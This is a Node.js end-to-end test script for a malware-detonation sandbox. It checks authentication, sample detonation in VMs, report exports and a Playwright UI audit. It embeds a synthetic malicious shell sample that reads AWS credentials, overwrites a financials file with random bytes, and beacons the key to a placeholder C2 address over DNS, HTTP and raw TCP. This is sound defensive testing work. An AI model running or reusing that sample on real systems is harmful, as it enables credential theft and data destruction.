#!/usr/bin/env node
/**
 * Wave 41 End-to-End Verification (MALVIM_AUTH_ENABLED=true, MALVIM_TEST_AUTH_BYPASS=0):
 * 1. Verifies unauthenticated requests to protected /sessions & /intel routes return 401 (including ?api_key= leaks).
 * 2. Authenticates via POST /api/v1/system/token (HttpOnly cookie + JWT Bearer).
 * 3. Detonates real linux_alpine malicious beacon + linux_ubuntu clean baseline via authenticated API.
 * 4. Verifies authenticated SSE stream (?token=<jwt>), PDF/STIX/artifacts.zip/bundle downloads (200 OK).
 * 5. Exercises Cockpit Report authenticated Blob download, /vault, /differential, /tools/retro-hunt,
 *    /tools/purple-team, /intel, and /tools/cluster in Playwright with 0 console/page/5xx errors.
 * 6. Saves screenshots:
 *    - wave41_differential_live_sessions.png
 *    - wave41_retrohunt_real_match.png
 *    - wave41_intel_and_cluster.png
 */

const fs = require('fs');
const path = require('path');
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8041';
const ADMIN_API_KEY = process.env.MALVIM_ADMIN_API_KEY || 'openware-admin-secret-key';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

function buildAlpineMaliciousScript() {
  return `#!/bin/sh
# WAVE41_YARA_SIGNATURE_MARKER
mkdir -p /tmp/.svc_cache
cat << 'EOF' > /tmp/.svc_cache/w41_beacon.sh
#!/bin/sh
echo "WAVE41_STAGE2_MARKER"
hostname >/dev/null 2>&1
sleep 25
EOF
chmod 0755 /tmp/.svc_cache/w41_beacon.sh

/tmp/.svc_cache/w41_beacon.sh &
CHILD_PID=$!

AWS_KEY=$(cat /root/.aws/credentials 2>/dev/null | grep -m1 aws_access_key_id | cut -d= -f2 | tr -d ' \\r\\n')
[ -n "$AWS_KEY" ] || AWS_KEY="AKIAIOSFODNN7CANARY"

python3 -c '
import os
p = "/root/Documents/financials.xlsx"
if os.path.exists("/root/Documents"):
    open(p + ".locked", "wb").write(os.urandom(8192))
    open(p, "wb").write(os.urandom(4096))
' 2>/dev/null

python3 -c '
import socket, sys, urllib.request
key = sys.argv[1]
try:
    q = bytearray(b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00")
    for part in "c2-gate.wave41.internal".split("."):
        q.append(len(part))
        q.extend(part.encode())
    q.extend(b"\\x00\\x00\\x01\\x00\\x01")
    us = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    us.settimeout(1.5)
    us.sendto(bytes(q), ("198.51.100.88", 53))
    try: us.recvfrom(512)
    except Exception: pass
    us.close()
except Exception:
    pass
try:
    urllib.request.urlopen("http://198.51.100.88:8080/wave41_gate?mode=beacon&k=" + key, timeout=4).read()
except Exception:
    pass
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(("198.51.100.88", 4444))
    s.sendall(b"WAVE41_C2_BEACON|beacon|" + key.encode() + b"\\n")
    s.close()
except Exception:
    pass
' "$AWS_KEY"

wait $CHILD_PID
`;
}

function buildUbuntuCleanScript() {
  return `#!/bin/sh
echo "WAVE41_UBUNTU_CLEAN_BASELINE"
sleep 12
`;
}

async function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

function assert(cond, msg) {
  if (!cond) {
    throw new Error(`ASSERTION FAILED: ${msg}`);
  }
}

async function verifyUnauthenticatedBlocked() {
  console.log('[1/7] Verifying unauthenticated RBAC rejection (401)...');
  const fd = new FormData();
  fd.append('file', new Blob(['#!/bin/sh\necho hi\n'], { type: 'text/plain' }), 'unauth.sh');

  const checks = await Promise.all([
    fetch(`${BASE_URL}/api/v1/sessions/detonate`, { method: 'POST', body: fd }),
    fetch(`${BASE_URL}/api/v1/sessions/sess_dummy/exec`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ command: 'id' }),
    }),
    fetch(`${BASE_URL}/api/v1/intel/stats`),
    fetch(`${BASE_URL}/api/v1/intel/blocklist.txt`),
    fetch(`${BASE_URL}/api/v1/sessions/sess_dummy/events?api_key=${ADMIN_API_KEY}`),
  ]);

  for (const [idx, res] of checks.entries()) {
    assert(res.status === 401, `Unauthenticated check #${idx} returned ${res.status}, expected 401`);
  }
  console.log('   OK: All 5 unauthenticated / query-key-leak probes returned HTTP 401.');
}

async function authenticateAdmin() {
  console.log('[2/7] Authenticating via POST /api/v1/system/token...');
  const res = await fetch(`${BASE_URL}/api/v1/system/token`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ api_key: ADMIN_API_KEY, user_id: 'wave41_soc_admin' }),
  });
  assert(res.ok, `Token exchange failed: HTTP ${res.status}`);
  const data = await res.json();
  assert(Boolean(data.access_token), 'Missing access_token in /system/token response');
  const setCookie = res.headers.get('set-cookie') || '';
  assert(setCookie.includes('openware_access_token='), `Expected HttpOnly cookie in Set-Cookie, got: ${setCookie}`);
  console.log(`   OK: JWT acquired (role=${data.role}) + HttpOnly cookie verified.`);
  return data;
}

async function detonateSample(token, osProfile, filename, scriptText) {
  const form = new FormData();
  form.append('file', new Blob([scriptText], { type: 'text/x-shellscript' }), filename);
  form.append('os_profile', osProfile);
  form.append('timeout_sec', '90');
  form.append('enable_network', 'true');

  const res = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${token}` },
    body: form,
  });
  if (res.status !== 201) {
    const errText = await res.text();
    throw new Error(`ASSERTION FAILED: Detonation failed (${osProfile}): HTTP ${res.status} ${errText}`);
  }
  return await res.json();
}

async function createCleanVm(token, osProfile) {
  const res = await fetch(`${BASE_URL}/api/v1/sessions`, {
    method: 'POST',
    headers: {
      Authorization: `Bearer ${token}`,
      'Content-Type': 'application/json',
    },
    body: JSON.stringify({ os_profile: osProfile, timeout_sec: 90, enable_network: true }),
  });
  if (res.status !== 201) {
    const errText = await res.text();
    throw new Error(`ASSERTION FAILED: Create clean VM failed (${osProfile}): HTTP ${res.status} ${errText}`);
  }
  return await res.json();
}

async function pollAlpineReady(token, sessionId, timeoutMs = 95000) {
  const start = Date.now();
  const headers = { Authorization: `Bearer ${token}` };
  while (Date.now() - start < timeoutMs) {
    const [evRes, sinksRes, hvRes] = await Promise.all([
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`, { headers }),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/network_sinks`, { headers }),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/honey_vault`, { headers }),
    ]);
    const events = evRes.ok ? await evRes.json() : [];
    const sinks = sinksRes.ok ? await sinksRes.json() : [];
    const hv = hvRes.ok ? await hvRes.json() : {};

    const hasHttp = sinks.some((s) => String(s.request || '').includes('wave41_gate'));
    const hasSleep = events.some((e) => String(e.actor?.cmdline || '').includes('sleep 25'));
    if (hv.breached && hasHttp && hasSleep) {
      return { eventsCount: events.length, sinksCount: sinks.length };
    }
    await sleep(1200);
  }
  throw new Error(`Timeout waiting for Alpine drill telemetry on ${sessionId}`);
}

async function pollUbuntuReady(token, sessionId, timeoutMs = 110000) {
  const start = Date.now();
  const headers = { Authorization: `Bearer ${token}` };
  while (Date.now() - start < timeoutMs) {
    const evRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`, { headers });
    const events = evRes.ok ? await evRes.json() : [];
    if (events.length >= 2) {
      return { eventsCount: events.length };
    }
    await sleep(1500);
  }
  throw new Error(`Timeout waiting for Ubuntu telemetry on ${sessionId}`);
}

async function verifyAuthenticatedExportsAndSse(token, sessionId) {
  console.log(`[4/7] Verifying authenticated SSE stream & export downloads for ${sessionId}...`);
  const headers = { Authorization: `Bearer ${token}` };

  // Test SSE ?token=<jwt> initial chunk reception
  const ac = new AbortController();
  const timer = setTimeout(() => ac.abort(), 4500);
  let sseStatus = 0;
  let sseChunk = '';
  try {
    const sseResp = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events?token=${encodeURIComponent(token)}`, {
      signal: ac.signal,
    });
    sseStatus = sseResp.status;
    const reader = sseResp.body.getReader();
    const { value } = await reader.read();
    if (value) sseChunk = new TextDecoder().decode(value);
  } catch (err) {
    if (err.name !== 'AbortError') throw err;
  } finally {
    clearTimeout(timer);
    ac.abort();
  }
  assert(sseStatus === 200, `Authenticated SSE returned status ${sseStatus}`);
  assert(sseChunk.length > 0, 'Authenticated SSE yielded empty initial chunk');

  // Test export endpoints
  for (const ep of [
    `/api/v1/sessions/${sessionId}/report.pdf`,
    `/api/v1/sessions/${sessionId}/export/stix`,
    `/api/v1/sessions/${sessionId}/export/artifacts.zip`,
    `/api/v1/sessions/${sessionId}/export/bundle`,
  ]) {
    const r = await fetch(`${BASE_URL}${ep}`, { headers });
    const buf = await r.arrayBuffer();
    assert(r.status === 200 && buf.byteLength > 50, `Export ${ep} failed: status=${r.status}, bytes=${buf.byteLength}`);
  }
  console.log('   OK: Authenticated SSE (200), PDF, STIX, artifacts.zip, and .openware bundle all succeeded.');
}

async function terminateSession(token, sessionId) {
  const res = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/terminate`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${token}` },
  });
  assert(res.ok, `Terminate ${sessionId} failed: HTTP ${res.status}`);
  // Give archival microtask a brief moment
  await sleep(1500);
}

async function main() {
  await verifyUnauthenticatedBlocked();
  const auth = await authenticateAdmin();
  const token = auth.access_token;

  console.log('[3/7] Detonating linux_alpine (malicious beacon) & linux_ubuntu (clean baseline)...');
  const alpineDet = await detonateSample(token, 'linux_alpine', 'wave41_alpine_beacon.sh', buildAlpineMaliciousScript());
  const alpineSessId = alpineDet.session_id;
  console.log(`   Alpine session started: ${alpineSessId}`);
  const alpineReady = await pollAlpineReady(token, alpineSessId);
  console.log(`   Alpine ready: events=${alpineReady.eventsCount}, sinks=${alpineReady.sinksCount}`);

  await verifyAuthenticatedExportsAndSse(token, alpineSessId);
  await terminateSession(token, alpineSessId);

  const ubuntuDet = await createCleanVm(token, 'linux_ubuntu');
  const ubuntuSessId = ubuntuDet.session_id;
  console.log(`   Ubuntu clean interactive VM started: ${ubuntuSessId}`);
  const ubuntuReady = await pollUbuntuReady(token, ubuntuSessId);
  console.log(`   Ubuntu ready: events=${ubuntuReady.eventsCount}`);
  await terminateSession(token, ubuntuSessId);

  console.log('[5/7] Launching Playwright UI audit with MALVIM_AUTH_ENABLED=true...');
  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-gpu'],
  });

  const consoleErrors = [];
  const pageErrors = [];
  const server5xx = [];

  try {
    const context = await browser.newContext({
      viewport: { width: 1440, height: 900 },
      acceptDownloads: true,
    });
    const page = await context.newPage();

    page.on('console', (msg) => {
      if (msg.type() === 'error') consoleErrors.push(msg.text());
    });
    page.on('pageerror', (err) => pageErrors.push(err.message));
    page.on('response', (resp) => {
      if (resp.status() >= 500) server5xx.push(`${resp.status()} ${resp.url()}`);
    });

    // Establish authenticated localStorage + HttpOnly cookie via login flow in browser context
    await page.goto(`${BASE_URL}/vault`, { waitUntil: 'domcontentloaded' });
    await page.evaluate(
      async ({ apiKey }) => {
        const res = await fetch('/api/v1/system/token', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ api_key: apiKey, user_id: 'wave41_ui_admin' }),
        });
        const data = await res.json();
        localStorage.setItem('openware_auth_token', data.access_token);
        localStorage.setItem('openware_auth_role', data.role || 'admin');
        localStorage.setItem('openware_auth_user', data.user_id || 'wave41_ui_admin');
        localStorage.setItem('openware_api_key', apiKey);
      },
      { apiKey: ADMIN_API_KEY }
    );

    // 5a. ReportView authenticated Blob download test
    console.log('   Visiting /report and testing authenticated STIX 2.1 Blob download...');
    await page.goto(`${BASE_URL}/report/${alpineSessId}`, { waitUntil: 'networkidle' });
    await sleep(1000);
    const stixDownloadPromise = page.waitForEvent('download', { timeout: 10000 });
    await page.getByRole('button', { name: /STIX 2\.1/i }).first().click();
    const stixDownload = await stixDownloadPromise;
    assert(
      stixDownload.suggestedFilename().includes('stix'),
      `Unexpected STIX download filename: ${stixDownload.suggestedFilename()}`
    );
    console.log(`   OK: ReportView authenticated STIX Blob download succeeded (${stixDownload.suggestedFilename()}).`);

    // 5b. Vault check
    console.log('   Visiting /vault...');
    await page.goto(`${BASE_URL}/vault`, { waitUntil: 'networkidle' });
    await sleep(1000);
    const vaultBody = await page.innerText('body');
    assert(vaultBody.includes('wave41_alpine_beacon.sh'), 'Alpine session missing from Threat Vault UI');
    assert(vaultBody.includes('clean_interactive_vm'), 'Ubuntu clean VM session missing from Threat Vault UI');

    // 5c. Differential view -> wave41_differential_live_sessions.png
    console.log('   Visiting /differential and capturing wave41_differential_live_sessions.png...');
    await page.goto(`${BASE_URL}/differential?session_a=${alpineSessId}&session_b=${ubuntuSessId}`, {
      waitUntil: 'networkidle',
    });
    await sleep(2000);
    const diffText = await page.innerText('body');
    assert(diffText.includes(alpineSessId) || diffText.includes('wave41_alpine_beacon.sh'), 'Differential missing Alpine session');
    assert(diffText.includes(ubuntuSessId) || diffText.includes('clean_interactive_vm') || diffText.includes('linux_ubuntu'), 'Differential missing Ubuntu session');
    await page.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave41_differential_live_sessions.png'),
      fullPage: false,
    });

    // 5d. Retro-Hunt view -> custom YARA scan hitting live Alpine session -> wave41_retrohunt_real_match.png
    console.log('   Visiting /tools/retro-hunt and running YARA hunt matching Alpine session...');
    await page.goto(`${BASE_URL}/tools/retro-hunt`, { waitUntil: 'networkidle' });
    await sleep(800);
    await page.click('#btn-rule-type-yara');
    const customYara = `rule Wave41_Live_Alpine_Beacon {
    meta:
        description = "Detects live Wave 41 Alpine multi-behavior beacon payload"
        level = "critical"
    strings:
        $sig1 = "WAVE41_YARA_SIGNATURE_MARKER" ascii
        $sig2 = "wave41_gate" ascii
    condition:
        any of them
}`;
    await page.fill('textarea', customYara);
    await page.click('#btn-run-retro-hunt');
    await page.waitForFunction(
      (sid) => document.body.innerText.includes(sid) || document.body.innerText.includes('wave41_alpine_beacon.sh'),
      alpineSessId,
      { timeout: 15000 }
    );
    await sleep(600);
    await page.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave41_retrohunt_real_match.png'),
      fullPage: false,
    });

    // 5e. Purple-Team view -> select live Alpine session & benchmark
    console.log('   Visiting /tools/purple-team and running live session benchmark...');
    await page.goto(`${BASE_URL}/tools/purple-team`, { waitUntil: 'networkidle' });
    await sleep(1000);
    await page.selectOption('#select-purple-target-session', alpineSessId);
    await sleep(1500);
    const ptText = await page.innerText('body');
    assert(ptText.includes('T1071.001') || ptText.includes('Detected'), 'Purple-Team missing benchmark results for Alpine session');

    // 5f. /intel & /tools/cluster -> capture & combine cleanly into wave41_intel_and_cluster.png
    console.log('   Visiting /intel & /tools/cluster...');
    await page.goto(`${BASE_URL}/intel`, { waitUntil: 'networkidle' });
    await sleep(1500);
    const intelText = await page.innerText('body');
    assert(intelText.includes('198.51.100.88') || intelText.includes('c2-gate.wave41.internal'), 'Threat Intel missing Wave 41 C2 indicators');
    const intelBuf = await page.screenshot({ fullPage: false });

    await page.goto(`${BASE_URL}/tools/cluster`, { waitUntil: 'networkidle' });
    await sleep(1500);
    const clusterText = await page.innerText('body');
    assert(clusterText.includes('API') || clusterText.includes('Cluster'), 'Cluster view did not render properly');
    const clusterBuf = await page.screenshot({ fullPage: false });

    // Composite 1440x1800 stacked high-res PNG showing both live views cleanly
    const compPage = await context.newPage();
    await compPage.setViewportSize({ width: 1440, height: 1800 });
    await compPage.setContent(`
      <html><body style="margin:0;padding:0;background:#030712;">
        <img src="data:image/png;base64,${intelBuf.toString('base64')}" style="display:block;width:1440px;height:900px;" />
        <img src="data:image/png;base64,${clusterBuf.toString('base64')}" style="display:block;width:1440px;height:900px;" />
      </body></html>
    `);
    await sleep(200);
    await compPage.screenshot({
      path: path.join(ARTIFACTS_DIR, 'wave41_intel_and_cluster.png'),
      fullPage: false,
    });
    await compPage.close();

    // Filter out expected 401/network messages if any? Wait: with valid auth we expect 0 console errors!
    console.log('[6/7] Checking runtime browser errors...');
    console.log(`   consoleErrors=${consoleErrors.length}, pageErrors=${pageErrors.length}, server5xx=${server5xx.length}`);
    if (consoleErrors.length) console.error('Console errors:', consoleErrors);
    if (pageErrors.length) console.error('Page errors:', pageErrors);
    if (server5xx.length) console.error('5xx errors:', server5xx);

    assert(consoleErrors.length === 0, `Browser console errors observed: ${consoleErrors.join('; ')}`);
    assert(pageErrors.length === 0, `Browser page errors observed: ${pageErrors.join('; ')}`);
    assert(server5xx.length === 0, `Server 5xx errors observed: ${server5xx.join('; ')}`);
    console.log('[7/7] PASS: Wave 41 live auth + multi-session QEMU + secondary views audit complete!');
  } finally {
    await browser.close();
  }
}

main().catch((err) => {
  console.error('VERIFICATION FAILED:', err);
  process.exit(1);
});
